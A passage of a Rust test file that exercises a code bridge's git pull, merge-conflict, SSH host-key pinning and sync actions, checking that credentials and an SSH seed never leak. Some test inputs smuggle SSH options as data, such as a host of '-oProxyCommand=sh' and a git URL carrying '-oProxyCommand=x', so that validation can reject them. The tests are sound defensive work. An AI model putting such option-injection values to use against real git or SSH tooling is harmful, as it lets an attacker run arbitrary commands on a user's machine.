    said.extend(bytes);
    for action in [GIT_STATUS, GIT_REMOTES, GIT_BRANCHES] {
        said.extend(send(action, project.id, 0, json!({})).bytes);
    }
    let config = fs::read(project.root().join(".git/config")).unwrap();
    said.extend(config);
    se_set_credential_provider(None);

    let purposes: Vec<(Value, Value)> = asked()
        .into_iter()
        .map(|(_, request, _)| (request["purpose"].clone(), request["project"].clone()))
        .collect();
    assert_eq!(
        purposes,
        [
            (json!("fetch"), json!(project.id)),
            (json!("push"), json!(project.id)),
            (json!("clone"), json!(0)),
        ]
    );
    let basic = base64::engine::general_purpose::STANDARD
        .encode([&b"x-access-token:"[..], SENTINEL].concat());
    assert!(
        server
            .seen()
            .authorizations
            .iter()
            .any(|a| a.contains(&basic)),
        "the token went to the GitHub host, which echoed it"
    );
    let text = String::from_utf8_lossy(&said);
    assert!(!text.contains("SENKO-SENTINEL"), "{text}");
    assert!(!text.contains(&basic));
}

// ---- Pull, conflicts, resolve and abort (SE_GIT_PULL, SE_GIT_CONFLICTS, SE_GIT_RESOLVE,
// SE_GIT_ABORT_MERGE) ----

const GIT_PULL: u32 = 107;
const GIT_CONFLICTS: u32 = 109;
const GIT_RESOLVE: u32 = 110;
const GIT_ABORT_MERGE: u32 = 111;

fn pull_input(url: &str, mode: &str) -> Value {
    json!({"url": url, "remoteName": "origin", "mode": mode,
           "author": {"name": "Ada", "email": "ada@example.com"}})
}

/// A commit on `refname` of `repo` with `a.txt` set to `text`.
fn commit_a(repo: &git2::Repository, refname: &str, text: &str) -> git2::Oid {
    let parent = repo
        .find_reference(refname)
        .unwrap()
        .peel_to_commit()
        .unwrap();
    let mut tree = repo.treebuilder(Some(&parent.tree().unwrap())).unwrap();
    tree.insert("a.txt", repo.blob(text.as_bytes()).unwrap(), 0o100644)
        .unwrap();
    let tree = repo.find_tree(tree.write().unwrap()).unwrap();
    let sig = git2::Signature::now("Test", "test@example.com").unwrap();
    repo.commit(Some(refname), &sig, &sig, text, &tree, &[&parent])
        .unwrap()
}

/// A project with `a.txt` committed on `main` and pushed to `remotes/r.git`; then the remote
/// and the project each change line 1 of `a.txt`.
fn diverged(remotes: &Path) -> (Project, String) {
    let bare = git_server::bare(&remotes.join("r.git"));
    let url = git_server::file_url(&remotes.join("r.git"));
    let project = Project::new(&[("a.txt", "base\n")]);
    let mut opts = git2::RepositoryInitOptions::new();
    opts.initial_head("main");
    let repo = git2::Repository::init_opts(project.root(), &opts).unwrap();
    let mut index = repo.index().unwrap();
    index.add_path(Path::new("a.txt")).unwrap();
    index.write().unwrap();
    let tree = repo.find_tree(index.write_tree().unwrap()).unwrap();
    let sig = git2::Signature::now("Test", "test@example.com").unwrap();
    repo.commit(Some("HEAD"), &sig, &sig, "init", &tree, &[])
        .unwrap();
    repo.remote_anonymous(&url)
        .unwrap()
        .push(&["refs/heads/main:refs/heads/main"], None)
        .unwrap();
    commit_a(&bare, "refs/heads/main", "theirs\n");
    commit_a(&repo, "HEAD", "ours\n");
    fs::write(project.root().join("a.txt"), "ours\n").unwrap();
    let mut index = repo.index().unwrap();
    index.add_path(Path::new("a.txt")).unwrap();
    index.write().unwrap();
    (project, url)
}

#[test]
fn git_merge_actions_need_a_project() {
    let _g = serial();
    let dir = TempDir::new().unwrap();
    let remotes = git_server::remotes(dir.path());
    git_server::bare(&remotes.join("r.git"));
    configure(dir.path(), Some(&remotes));
    let url = git_server::file_url(&remotes.join("r.git"));
    let local = [
        (GIT_CONFLICTS, json!({})),
        (GIT_RESOLVE, json!({"path": "a.txt", "take": "ours"})),
        (GIT_ABORT_MERGE, json!({})),
    ];
    for (action, input) in local
        .iter()
        .cloned()
        .chain([(GIT_PULL, pull_input(&url, "ff"))])
    {
        assert_eq!(send(action, 0, 0, input.clone()).status, HANDLE, "{action}");
        assert_eq!(send(action, u64::MAX, 0, input).status, HANDLE, "{action}");
    }
    let project = Project::new(&[("a.txt", "one\n")]);
    for (action, input) in local {
        let out = send(action, project.id, 0, input);
        assert_eq!(out.status, INVALID, "action {action}");
        assert_eq!(out.json()["code"], "notRepo", "action {action}");
    }
    let (last, _) = drain_bytes(job_of(&send(
        GIT_PULL,
        project.id,
        0,
        pull_input(&url, "ff"),
    )));
    assert_eq!(last["result"]["failure"], "notRepo", "{last}");
    // Checked before a job starts: the call's status, no job.
    for (input, code) in [
        (json!({"url": url, "remoteName": "origin"}), "badRequest"),
        (
            json!({"url": url, "remoteName": "origin", "mode": "rebase"}),
            "badRequest",
        ),
        (
            json!({"url": url, "remoteName": "origin", "mode": "merge"}),
            "badRequest",
        ),
        (
            json!({"url": url, "remoteName": "-x", "mode": "ff"}),
            "badRequest",
        ),
        (
            json!({"url": "ssh://h/r.git", "remoteName": "origin", "mode": "ff"}),
            "badRemote",
        ),
    ] {
        let out = send(GIT_PULL, project.id, 0, input.clone());
        assert_eq!(out.status, INVALID, "{input}");
        assert_eq!(out.json()["code"], code, "{input}");
    }
    assert_eq!(
        send(
            GIT_RESOLVE,
            project.id,
            0,
            json!({"path": "a.txt", "take": "mine"})
        )
        .json()["code"],
        "badRequest"
    );
    assert_eq!(
        call(GIT_PULL, project.id, 0, &vec![b' '; (16 << 10) + 1]).status,
        INVALID
    );
}

#[test]
fn pull_conflicts_resolve_and_abort_through_the_bridge() {
    let _g = serial();
    let dir = TempDir::new().unwrap();
    let remotes = git_server::remotes(dir.path());
    configure(dir.path(), Some(&remotes));
    let (project, url) = diverged(&remotes);
    let ours = head_of(&project.root());

    let (last, _) = drain_bytes(job_of(&send(
        GIT_PULL,
        project.id,
        0,
        pull_input(&url, "ff"),
    )));
    assert_eq!(last["status"], INVALID);
    assert_eq!(last["result"]["failure"], "rejected", "{last}");

    let (last, _) = drain_bytes(job_of(&send(
        GIT_PULL,
        project.id,
        0,
        pull_input(&url, "merge"),
    )));
    assert_eq!(last["status"], OK, "{last}");
    assert_eq!(
        last["result"],
        json!({"outcome": "conflicts", "head": ours, "conflicts": ["a.txt"]})
    );
    let status = send(GIT_STATUS, project.id, 0, json!({})).json();
    assert_eq!(status["merging"], true);
    let out = send(GIT_CONFLICTS, project.id, 0, json!({}));
    assert_eq!(out.status, OK);
    assert_eq!(
        out.json(),
        json!([{"path": "a.txt", "binary": false, "truncated": false,
                "present": {"base": true, "ours": true, "theirs": true},
                "base": "base\n", "ours": "ours\n", "theirs": "theirs\n"}])
    );
    assert_eq!(
        send(GIT_CONFLICTS, project.id, 0, json!({"path": "b.txt"})).json(),
        json!([])
    );
    let out = send(
        GIT_RESOLVE,
        project.id,
        0,
        json!({"path": "a.txt", "take": "working"}),
    );
    assert_eq!(out.status, INVALID);
    assert_eq!(out.json()["code"], "markersRemain");
    // A pull while merging: the job ends "merging".
    let (last, _) = drain_bytes(job_of(&send(
        GIT_PULL,
        project.id,
        0,
        pull_input(&url, "merge"),
    )));
    assert_eq!(last["result"]["failure"], "merging", "{last}");

    let out = send(GIT_ABORT_MERGE, project.id, 0, json!({}));
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    assert_eq!(out.json()["merging"], false);
    assert_eq!(out.json()["head"], ours);
    assert_eq!(
        fs::read_to_string(project.root().join("a.txt")).unwrap(),
        "ours\n"
    );

    drain_bytes(job_of(&send(
        GIT_PULL,
        project.id,
        0,
        pull_input(&url, "merge"),
    )));
    let out = send(
        GIT_RESOLVE,
        project.id,
        0,
        json!({"path": "a.txt", "take": "theirs"}),
    );
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    assert_eq!(out.json()["merging"], true);
    assert_eq!(
        fs::read_to_string(project.root().join("a.txt")).unwrap(),
        "theirs\n"
    );
    let out = send(
        GIT_COMMIT,
        project.id,
        0,
        json!({"message": "Merge", "author": {"name": "Ada", "email": "ada@example.com"}}),
    );
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    let repo = git2::Repository::open(project.root()).unwrap();
    assert_eq!(
        repo.head()
            .unwrap()
            .peel_to_commit()
            .unwrap()
            .parent_count(),
        2
    );
    for (action, input) in [
        (GIT_ABORT_MERGE, json!({})),
        (GIT_RESOLVE, json!({"path": "a.txt", "take": "ours"})),
    ] {
        let out = send(action, project.id, 0, input);
        assert_eq!(out.status, INVALID);
        assert_eq!(out.json()["code"], "notMerging");
    }
    // Up to date now.
    let (last, _) = drain_bytes(job_of(&send(
        GIT_PULL,
        project.id,
        0,
        pull_input(&url, "ff"),
    )));
    assert_eq!(last["result"]["outcome"], "upToDate", "{last}");
}

// ---- SSH: the device key, pinned host keys and the connection test (Phase 4, Task 6a) ----

const SSH_PUBLIC_KEY: u32 = 112;
const SSH_TRUST: u32 = 113;
const SSH_FORGET: u32 = 114;
const SSH_TEST: u32 = 115;
/// A chat's run in a machine's work folder: project 0, no sync.
const SSH_RUN: u32 = 121;

#[path = "../../engine/tests/support/ssh_server.rs"]
mod ssh_server;

/// A device seed for these tests (not the provider's sentinel, which is a token).
const SSH_SEED: [u8; 32] = [
    0x9d, 0x61, 0xb1, 0x9d, 0xef, 0xfd, 0x5a, 0x60, 0xba, 0x84, 0x4a, 0xf4, 0x92, 0xec, 0x2c, 0xc4,
    0x44, 0x49, 0xc5, 0x69, 0x7b, 0x32, 0x69, 0x19, 0x70, 0x3b, 0xac, 0x03, 0x1c, 0xae, 0x7f, 0x60,
];

fn ssh_machine(port: u16) -> Value {
    json!({
        "id": "6f1c2a8e-0b7d-4a4e-9d55-3f2c9a1b7e10", "name": "Test Mac", "host": "127.0.0.1",
        "port": port, "user": "builder", "workFolder": "~/senko-builds",
    })
}

fn ssh_server_for_seed(host_seed: [u8; 32]) -> ssh_server::SshServer {
    ssh_server::SshServer::start(ssh_server::Options {
        host_seed,
        authorized: vec![ssh_server::key_from_seed(&SSH_SEED).public_key().clone()],
        password_only: false,
    })
}

/// The seed in every form a leak could take.
fn seed_forms() -> Vec<Vec<u8>> {
    use base64::Engine as _;
    let hex: String = SSH_SEED.iter().map(|b| format!("{b:02x}")).collect();
    vec![
        SSH_SEED.to_vec(),
        hex.clone().into_bytes(),
        hex.to_uppercase().into_bytes(),
        base64::engine::general_purpose::STANDARD
            .encode(SSH_SEED)
            .into_bytes(),
        base64::engine::general_purpose::STANDARD_NO_PAD
            .encode(SSH_SEED)
            .into_bytes(),
        format!("{:?}", SSH_SEED).into_bytes(),
    ]
}

fn assert_no_seed(bytes: &[u8], what: &str) {
    for form in seed_forms() {
        assert!(
            !bytes.windows(form.len()).any(|w| w == form.as_slice()),
            "the seed is in {what}"
        );
    }
}

#[test]
fn ssh_actions_take_project_zero_and_check_their_input() {
    let _g = serial();
    let dir = TempDir::new().unwrap();
    configure(dir.path(), None);
    let fp = format!("SHA256:{}", "A".repeat(43));
    for (action, input) in [
        (SSH_PUBLIC_KEY, json!({})),
        (
            SSH_TRUST,
            json!({"host": "mac.local", "port": 22, "fingerprint": fp}),
        ),
        (SSH_FORGET, json!({"host": "mac.local", "port": 22})),
        (SSH_TEST, json!({"machine": ssh_machine(22)})),
        (
            SSH_RUN,
            json!({"machine": ssh_machine(22), "command": "true", "cols": 80, "rows": 24}),
        ),
    ] {
        let out = send(action, 7, 0, input.clone());
        assert_eq!(out.status, INVALID, "{action}");
        assert_eq!(out.json()["code"], "badRequest", "{action}");
        let mut extra = input.clone();
        extra["password"] = json!("hunter2");
        let out = send(action, 0, 0, extra);
        assert_eq!(out.status, INVALID, "{action}");
        assert_eq!(out.json()["code"], "badRequest", "{action}");
        assert!(!String::from_utf8_lossy(&out.bytes).contains("hunter2"));
        assert_eq!(
            call(action, 0, 0, &vec![b' '; (16 << 10) + 1]).status,
            INVALID,
            "{action}"
        );
    }
    // A machine that breaks the rules starts no job.
    let mut machine = ssh_machine(22);
    machine["host"] = json!("-oProxyCommand=sh");
    let out = send(SSH_TEST, 0, 0, json!({"machine": machine}));
    assert_eq!(out.status, INVALID);
    assert_eq!(out.json()["code"], "badRequest");
    for bad in [
        json!({"machine": machine, "command": "true", "cols": 80, "rows": 24}),
        json!({"machine": ssh_machine(22), "command": " ", "cols": 80, "rows": 24}),
        json!({"machine": ssh_machine(22), "command": "true", "cols": 0, "rows": 24}),
    ] {
        let out = send(SSH_RUN, 0, 0, bad.clone());
        assert_eq!(out.status, INVALID, "{bad}");
        assert_eq!(out.json()["code"], "badRequest", "{bad}");
    }
    for bad in [
        json!({"host": "mac.local", "port": 22, "fingerprint": "SHA256:x"}),
        json!({"host": "a b", "port": 22, "fingerprint": fp}),
        json!({"host": "mac.local", "port": 0, "fingerprint": fp}),
    ] {
        let out = send(SSH_TRUST, 0, 0, bad.clone());
        assert_eq!(out.status, INVALID, "{bad}");
        assert_eq!(out.json()["code"], "badRequest", "{bad}");
    }
    assert!(!dir.path().join("state/known_hosts.json").exists());
}

#[test]
fn ssh_public_key_json_shape() {
    let _g = serial();
    se_set_credential_provider(Some(test_provider));
    answer(0, &SSH_SEED, 0);
    let out = send(SSH_PUBLIC_KEY, 0, 0, json!({}));
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    let body = out.json();
    let keys: Vec<&String> = body.as_object().unwrap().keys().collect();
    assert_eq!(keys, ["fingerprint", "openssh"]);
    let line = body["openssh"].as_str().unwrap();
    assert!(
        line.starts_with("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI"),
        "{line}"
    );
    assert!(line.ends_with(" senko"), "{line}");
    assert_eq!(
        body["fingerprint"],
        ssh_server::key_from_seed(&SSH_SEED)
            .public_key()
            .fingerprint(russh::keys::HashAlg::Sha256)
            .to_string()
    );
    assert_no_seed(&out.bytes, "the reply");
    assert_eq!(
        asked(),
        [(
            SE_CRED_SSH_SEED,
            json!({"kind": "sshSeed", "purpose": "ssh", "project": 0}),
            CREDENTIAL_OUT_BYTES
        )]
    );
    // The host's comment, checked.
    let out = send(SSH_PUBLIC_KEY, 0, 0, json!({"comment": "senko-ipad"}));
    assert!(
        out.json()["openssh"]
            .as_str()
            .unwrap()
            .ends_with(" senko-ipad")
    );
    let out = send(SSH_PUBLIC_KEY, 0, 0, json!({"comment": "a b"}));
    assert_eq!(out.status, INVALID);
    assert_eq!(out.json()["code"], "badRequest");
    // No seed (none, a short one, or no provider at all): "auth".
    for (status, bytes) in [(1, &SSH_SEED[..]), (0, &SSH_SEED[..31])] {
        answer(status, bytes, 0);
        let out = send(SSH_PUBLIC_KEY, 0, 0, json!({}));
        assert_eq!(out.status, INVALID);
        assert_eq!(out.json()["code"], "auth");
    }
    se_set_credential_provider(None);
    let out = send(SSH_PUBLIC_KEY, 0, 0, json!({}));
    assert_eq!(out.json()["code"], "auth");
}

#[test]
fn ssh_trust_test_and_forget_through_the_bridge() {
    let _g = serial();
    let dir = TempDir::new().unwrap();
    configure(dir.path(), None);
    se_set_credential_provider(Some(test_provider));
    answer(0, &SSH_SEED, 0);
    let host_a = [0xa1; 32];
    let host_b = [0xb2; 32];
    let server = ssh_server_for_seed(host_a);
    let fp_a = server.fingerprint();
    let test = || {
        drain_bytes(job_of(&send(
            SSH_TEST,
            0,
            0,
            json!({"machine": ssh_machine(server.port)}),
        )))
    };
    let mut seen = Vec::new();

    // First contact: the fingerprint, nothing sent, the seed never asked for.
    let (last, bytes) = test();
    seen.extend(bytes);
    assert_eq!(last["status"], INVALID, "{last}");
    assert_eq!(last["result"]["failure"], "hostKeyUnknown", "{last}");
    assert_eq!(
        last["result"]["detail"],
        json!({"host": "127.0.0.1", "port": server.port, "fingerprint": fp_a})
    );
    assert!(!server.saw_auth());
    assert!(asked().is_empty());

    // Trusted: the test runs uname on the machine and resolves the work folder.
    let out = send(
        SSH_TRUST,
        0,
        0,
        json!({"host": "127.0.0.1", "port": server.port, "fingerprint": fp_a}),
    );
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    assert!(out.bytes.is_empty());
    let saved: Value =
        serde_json::from_slice(&fs::read(dir.path().join("state/known_hosts.json")).unwrap())
            .unwrap();
    assert_eq!(saved, json!({format!("127.0.0.1:{}", server.port): fp_a}));
    let (last, bytes) = test();
    seen.extend(bytes);
    assert_eq!(last["status"], OK, "{last}");
    let result = last["result"].as_object().unwrap();
    assert_eq!(result.keys().collect::<Vec<_>>(), ["uname", "workFolder"]);
    assert!(!result["uname"].as_str().unwrap().is_empty());
    assert_eq!(
        Path::new(result["workFolder"].as_str().unwrap()),
        server.home().join("senko-builds")
    );
    assert_eq!(asked().len(), 1);
    assert_eq!(
        asked()[0].1,
        json!({"kind": "sshSeed", "purpose": "ssh", "project": 0})
    );

    // The machine's key changes: blocked before authentication, and the new key cannot be
    // trusted over the old one.
    server.set_host_seed(host_b);
    server.clear_events();
    answer(0, &SSH_SEED, 0);
    let (last, bytes) = test();
    seen.extend(bytes);
    assert_eq!(last["result"]["failure"], "hostKeyChanged", "{last}");
    assert_eq!(last["result"]["detail"]["expected"], fp_a);
    assert_eq!(last["result"]["detail"]["actual"], server.fingerprint());
    assert!(!server.saw_auth());
    assert!(asked().is_empty());
    let out = send(
        SSH_TRUST,
        0,
        0,
        json!({"host": "127.0.0.1", "port": server.port, "fingerprint": server.fingerprint()}),
    );
    assert_eq!(out.status, INVALID);
    assert_eq!(out.json()["code"], "hostKeyChanged");

    // Forget, then the new key is unknown (twice is fine).
    for _ in 0..2 {
        let out = send(
            SSH_FORGET,
            0,
            0,
            json!({"host": "127.0.0.1", "port": server.port}),
        );
        assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    }
    let (last, bytes) = test();
    seen.extend(bytes);
    assert_eq!(last["result"]["failure"], "hostKeyUnknown", "{last}");
    assert_eq!(
        last["result"]["detail"]["fingerprint"],
        server.fingerprint()
    );

    // Trusted again, but the provider has no seed: "auth", nothing authenticated.
    let out = send(
        SSH_TRUST,
        0,
        0,
        json!({"host": "127.0.0.1", "port": server.port, "fingerprint": server.fingerprint()}),
    );
    assert_eq!(out.status, OK);
    answer(1, &[], 0);
    let (last, bytes) = test();
    seen.extend(bytes);
    assert_eq!(last["result"]["failure"], "auth", "{last}");
    assert!(!server.saw_auth());

    // A cancelled test ends as "cancelled".
    let silent = ssh_server::SilentListener::start();
    let job = job_of(&send(
        SSH_TEST,
        0,
        0,
        json!({"machine": ssh_machine(silent.port)}),
    ));
    assert_eq!(cancel(job).status, OK);
    let (last, bytes) = drain_bytes(job);
    seen.extend(bytes);
    assert_eq!(last["result"]["failure"], "cancelled", "{last}");

    se_set_credential_provider(None);
    seen.extend(fs::read(dir.path().join("state/known_hosts.json")).unwrap());
    assert_no_seed(&seen, "a job update or the known hosts file");
}

#[test]
fn a_pulls_record_lives_in_the_state_folder_and_abort_goes_by_it() {
    let _g = serial();
    let dir = TempDir::new().unwrap();
    let remotes = git_server::remotes(dir.path());
    configure(dir.path(), Some(&remotes));
    let (project, url) = diverged(&remotes);
    let ours = head_of(&project.root());
    let (last, _) = drain_bytes(job_of(&send(
        GIT_PULL,
        project.id,
        0,
        pull_input(&url, "merge"),
    )));
    assert_eq!(last["result"]["outcome"], "conflicts", "{last}");
    let records = || fs::read_dir(dir.path().join("state/git-checkout")).map_or(0, |d| d.count());
    assert_eq!(
        records(),
        1,
        "the merge in progress is recorded in stateDir"
    );
    fs::remove_file(project.root().join(".git/MERGE_HEAD")).unwrap();
    assert_eq!(
        send(GIT_STATUS, project.id, 0, json!({})).json()["merging"],
        true
    );
    let out = send(GIT_ABORT_MERGE, project.id, 0, json!({}));
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    assert_eq!(out.json()["merging"], false);
    assert_eq!(out.json()["head"], ours);
    assert_eq!(out.json()["kept"], json!([]));
    assert_eq!(
        fs::read_to_string(project.root().join("a.txt")).unwrap(),
        "ours\n"
    );
    assert_eq!(records(), 0);
    // A conflicted file edited since the pull is kept, named, and the record still goes.
    drain_bytes(job_of(&send(
        GIT_PULL,
        project.id,
        0,
        pull_input(&url, "merge"),
    )));
    fs::write(project.root().join("a.txt"), "my resolution\n").unwrap();
    let out = send(GIT_ABORT_MERGE, project.id, 0, json!({}));
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    assert_eq!(out.json()["kept"], json!(["a.txt"]));
    assert_eq!(out.json()["merging"], false);
    assert_eq!(
        fs::read_to_string(project.root().join("a.txt")).unwrap(),
        "my resolution\n"
    );
    assert_eq!(records(), 0);
}

/// Git over SSH through the bridge: the URL is checked at the call (a path that could be an
/// option, no user name, no stateDir: nothing starts); the host key decides before anything is
/// sent; then push, fetch, pull and an `"auth":"ssh"` clone run with the device seed asked of
/// the provider for the project, and the seed is in no reply, update or file.
#[test]
fn git_over_ssh_through_the_bridge() {
    let _g = serial();
    let dir = TempDir::new().unwrap();
    let remotes = git_server::remotes(dir.path());
    let bare = git_server::bare(&remotes.join("r.git"));
    configure(dir.path(), None);
    se_set_credential_provider(Some(test_provider));
    answer(0, &SSH_SEED, 0);
    let server = ssh_server_for_seed([0xa1; 32]);
    server.serve_git(&remotes);
    let url = format!("ssh://git@127.0.0.1:{}/r.git", server.port);
    let project = git_project();
    fs::write(project.root().join("a.txt"), "one\n").unwrap();
    fs::remove_file(project.root().join("new.txt")).unwrap();
    let head = head_of(&project.root());
    let mut seen = Vec::new();

    // Checked at the call: no job starts, nothing connects.
    let jobs = senko_code_bridge::jobs::__job_counts().0;
    let port = server.port;
    for bad in [
        "git@127.0.0.1:-oProxyCommand=x".to_string(),
        format!("ssh://git@127.0.0.1:{port}/~-r.git"),
        format!("ssh://git@127.0.0.1:{port}/r'.git"),
        format!("ssh://127.0.0.1:{port}/r.git"),
        format!("ssh://git:pw@127.0.0.1:{port}/r.git"),
    ] {
        for (action, input) in [
            (GIT_FETCH, fetch_input(&bad)),
            (GIT_PULL, pull_input(&bad, "ff")),
            (GIT_PUSH, push_input(&bad, "main", false, &head)),
        ] {
            let out = send(action, project.id, 0, input);
            assert_eq!(
                (out.status, out.json()["code"].as_str()),
                (INVALID, Some("badRemote")),
                "{bad}"
            );
            assert!(!String::from_utf8_lossy(&out.bytes).contains(&bad));
        }
    }
    assert_eq!(senko_code_bridge::jobs::__job_counts().0, jobs);
    assert!(server.events().is_empty(), "{:?}", server.events());

    // Unknown host: the fingerprint for the person, the seed never asked, nothing pushed.
    let (last, bytes) = drain_bytes(job_of(&send(
        GIT_PUSH,
        project.id,
        0,
        push_input(&url, "main", true, &head),
    )));
    seen.extend(bytes);
    assert_eq!(last["status"], INVALID, "{last}");
    assert_eq!(last["result"]["failure"], "hostKeyUnknown", "{last}");
    assert_eq!(
        last["result"]["detail"],
        json!({"host": "127.0.0.1", "port": server.port, "fingerprint": server.fingerprint()})
    );
    assert!(asked().is_empty());
    assert!(!server.saw_auth());
    assert!(bare.find_reference("refs/heads/main").is_err());

    // Trusted: the push lands, with the seed asked once for this project.
    let trust =
        json!({"host": "127.0.0.1", "port": server.port, "fingerprint": server.fingerprint()});
    assert_eq!(send(SSH_TRUST, 0, 0, trust).status, OK);
    let (last, bytes) = drain_bytes(job_of(&send(
        GIT_PUSH,
        project.id,
        0,
        push_input(&url, "main", true, &head),
    )));
    seen.extend(bytes);
    assert_eq!(last["status"], OK, "{last}");
    assert_eq!(
        last["result"],
        json!({"branch": "main", "oid": head, "tracking": "origin/main", "upstream": "origin/main"})
    );
    assert_eq!(
        bare.find_reference("refs/heads/main")
            .unwrap()
            .target()
            .map(|o| o.to_string()),
        Some(head.clone())
    );
    let requests = asked();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].0, SE_CRED_SSH_SEED);
    assert_eq!(
        requests[0].1,
        json!({"kind": "sshSeed", "purpose": "ssh", "project": project.id})
    );

    // Fetch, then a fast-forward pull, over the same remote.
    let theirs = git_server::commits(&bare, "main", 2, 0);
    let (last, bytes) = drain_bytes(job_of(&send(GIT_FETCH, project.id, 0, fetch_input(&url))));
    seen.extend(bytes);
    assert_eq!(
        last["result"],
        json!({"updated": 1, "shallow": false}),
        "{last}"
    );
    let (last, bytes) = drain_bytes(job_of(&send(
        GIT_PULL,
        project.id,
        0,
        pull_input(&url, "ff"),
    )));
    seen.extend(bytes);
    assert_eq!(last["result"]["outcome"], "fastForward", "{last}");
    assert_eq!(head_of(&project.root()), theirs.to_string());

    // A clone over SSH needs "auth":"ssh"; with it, it is done.
    let parent = TempDir::new().unwrap();
    let parent_path = parent.path().canonicalize().unwrap();
    let out = clone_start(json!({"url": url, "parent": parent_path, "name": "c", "depth": 1}));
    assert_eq!(out.status, INVALID);
    let out = clone_start(
        json!({"url": url, "parent": parent_path, "name": "c", "depth": 1, "auth": "ssh"}),
    );
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    let (state, bytes) = clone_to_end(out.json()["clone"].as_u64().unwrap());
    seen.extend(bytes);
    assert_eq!(state["phase"], "done", "{state}");
    assert!(state.get("detail").is_none(), "{state}");
    assert_eq!(head_of(&parent_path.join("c")), theirs.to_string());

    // The machine's host key changes: the clone fails with both fingerprints.
    server.set_host_seed([0xb2; 32]);
    let out = clone_start(
        json!({"url": url, "parent": parent_path, "name": "d", "depth": 1, "auth": "ssh"}),
    );
    let (state, bytes) = clone_to_end(out.json()["clone"].as_u64().unwrap());
    seen.extend(bytes);
    assert_eq!(state["failure"], "hostKeyChanged", "{state}");
    assert_eq!(state["detail"]["actual"], server.fingerprint());

    seen.extend(fs::read(dir.path().join("state/known_hosts.json")).unwrap());
    seen.extend(fs::read(project.root().join(".git/config")).unwrap());
    assert_no_seed(&seen, "a reply, an update or a file");
}

const SYNC: u32 = 116;
const SYNC_PROJECT: &str = "3b0d1c52-9f8e-4b55-8a41-1d6c2f0e7a90";
const SYNC_DEVICE: &str = "d2f4a6b8-0c1e-4f3a-9b7d-5e6f7a8b9c0d";

fn sync_input(port: u16) -> Value {
    json!({
        "machine": ssh_machine(port),
        "mirror": {"projectId": SYNC_PROJECT, "deviceId": SYNC_DEVICE, "name": "My App"},
    })
}

#[test]
fn sync_through_the_bridge() {
    let _g = serial();
    let dir = TempDir::new().unwrap();
    configure(dir.path(), None);
    se_set_credential_provider(Some(test_provider));
    answer(0, &SSH_SEED, 0);
    let server = ssh_server_for_seed([0xa1; 32]);
    let project = Project::new(&[("a.txt", "one\n"), ("src/b.swift", "let b = 1\n")]);
    let port = server.port;
    let mut seen = Vec::new();

    // Checked at the call: no job starts, nothing connects.
    let jobs = senko_code_bridge::jobs::__job_counts().0;
    assert_eq!(send(SYNC, 0, 0, sync_input(port)).status, HANDLE);
    assert_eq!(send(SYNC, 9_999_999, 0, sync_input(port)).status, HANDLE);
    let mut bad_inputs = Vec::new();
    let mut input = sync_input(port);
    input["machine"]["port"] = json!(0);
    bad_inputs.push((input, "badRequest"));
    let mut input = sync_input(port);
    input["machine"]["workFolder"] = json!("~/");
    bad_inputs.push((input, "badRequest"));
    let mut input = sync_input(port);
    input["mirror"]["projectId"] = json!("../x");
    bad_inputs.push((input, "badRequest"));
    let mut input = sync_input(port);
    input["mirror"]["deviceId"] = json!("");
    bad_inputs.push((input, "badRequest"));
    let mut input = sync_input(port);
    input["mirror"]["password"] = json!("hunter2");
    bad_inputs.push((input, "badRequest"));
    let mut input = sync_input(port);
    input["mirror"]["remote"] = json!({"name": "-x", "url": "https://github.com/o/r.git"});
    bad_inputs.push((input, "badRequest"));
    let mut input = sync_input(port);
    input["mirror"]["remote"] =
        json!({"name": "origin", "url": "https://me:pw@github.com/o/r.git"});
    bad_inputs.push((input, "badRemote"));
    for (input, code) in bad_inputs {
        let out = send(SYNC, project.id, 0, input.clone());
        assert_eq!(
            (out.status, out.json()["code"].as_str()),
            (INVALID, Some(code)),
            "{input}"
        );
        let text = String::from_utf8_lossy(&out.bytes);
        assert!(
            !text.contains("hunter2") && !text.contains("me:pw"),
            "{text}"
        );
    }
    let big = json!({"machine": ssh_machine(port), "mirror": {"projectId": SYNC_PROJECT,
        "deviceId": SYNC_DEVICE, "name": "x".repeat(17 << 10)}});
    assert_eq!(send(SYNC, project.id, 0, big).status, INVALID);
    assert_eq!(senko_code_bridge::jobs::__job_counts().0, jobs);
    assert!(server.events().is_empty(), "{:?}", server.events());

    // Unknown host: the fingerprint for the person, the seed never asked, nothing sent.
    let (last, bytes) = drain_bytes(job_of(&send(SYNC, project.id, 0, sync_input(port))));
    seen.extend(bytes);
    assert_eq!(last["status"], INVALID, "{last}");
    assert_eq!(last["result"]["failure"], "hostKeyUnknown", "{last}");
    assert_eq!(
        last["result"]["detail"],
        json!({"host": "127.0.0.1", "port": port, "fingerprint": server.fingerprint()})
    );
    assert!(asked().is_empty());
    assert!(!server.saw_auth());

    // Trusted: the project lands in ~/senko-builds/My-App, the seed asked once for this project.
    let trust = json!({"host": "127.0.0.1", "port": port, "fingerprint": server.fingerprint()});
    assert_eq!(send(SSH_TRUST, 0, 0, trust).status, OK);
    let updates = drain(job_of(&send(SYNC, project.id, 0, sync_input(port))));
    let last = updates.last().unwrap().clone();
    seen.extend(serde_json::to_vec(&updates).unwrap());
    assert_eq!(last["status"], OK, "{last}");
    let result = last["result"].as_object().unwrap();
    assert_eq!(
        result.keys().collect::<Vec<_>>(),
        ["bytes", "deleted", "mirror", "sent", "skipped"]
    );
    let mirror = server.home().join("senko-builds/My-App");
    assert_eq!(
        result["mirror"],
        json!(mirror.canonicalize().unwrap().to_str().unwrap())
    );
    assert_eq!(result["sent"], 3, "{last}");
    assert_eq!(
        (result["deleted"].clone(), result["skipped"].clone()),
        (json!(0), json!(0))
    );
    assert_eq!(fs::read(mirror.join("a.txt")).unwrap(), b"one\n");
    assert_eq!(
        fs::read(mirror.join("src/b.swift")).unwrap(),
        b"let b = 1\n"
    );
    let marker: Value =
